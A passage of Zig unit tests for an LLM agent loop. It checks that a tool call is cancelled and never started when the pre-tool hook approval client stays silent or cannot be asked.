    var o = try loop.run(testing.allocator, .{ .tok = &tok, .gen = .{ .ctx = &script, .step = Script.step }, .reg = &reg, .tenv = &tenv, .hooks = .{ .before = true } }, .{ .prompt = try tok.encode(a, "hi"), .thinking = false, .conversation = "cn" }, .{ .ctx = &n, .f = Now.f, .answer_now = &n.flag });
    defer o.deinit();
    try testing.expect(!o.steps[0].ok);
}

test "hooks server: a client that stays and never answers, or cannot be asked, gets its call cancelled" {
    var arena = std.heap.ArenaAllocator.init(testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();
    var tok = try fixture.tokenizer(testing.allocator);
    defer tok.deinit();
    var reg: tool.Registry = .{ .gpa = testing.allocator };
    defer reg.deinit();
    try reg.add(.{ .name = "mcp__t__do", .description = "d", .schema = "{}", .call = Echo.call });
    const call = "<tool_call>\n<function=mcp__t__do>\n</function>\n</tool_call>";
    const tenv: tool.Env = .{};
    for ([_]bool{ false, true }) |parallel| for ([_]bool{ false, true }) |can_ask| {
        var script: Script = .{ .tok = &tok, .replies = &.{ call, "done" } };
        var log: Events = .{ .a = a };
        var o = try loop.run(testing.allocator, .{ .tok = &tok, .gen = .{ .ctx = &script, .step = Script.step }, .reg = &reg, .tenv = &tenv, .parallel = parallel, .hooks = .{ .before = true, .wait_ms = 100 } }, .{ .prompt = try tok.encode(a, "hi"), .thinking = false, .conversation = "cq" }, .{ .ctx = &log, .f = Events.f, .can_ask = can_ask });
        defer o.deinit();
        try testing.expect(!o.steps[0].ok);
        try testing.expect(std.mem.indexOf(u8, try tok.decode(a, script.prompts.items[1]), "could not be asked") != null);
        try testing.expect(std.mem.indexOf(u8, log.log.items, "\"type\":\"tool_start\"") == null);
    };
}
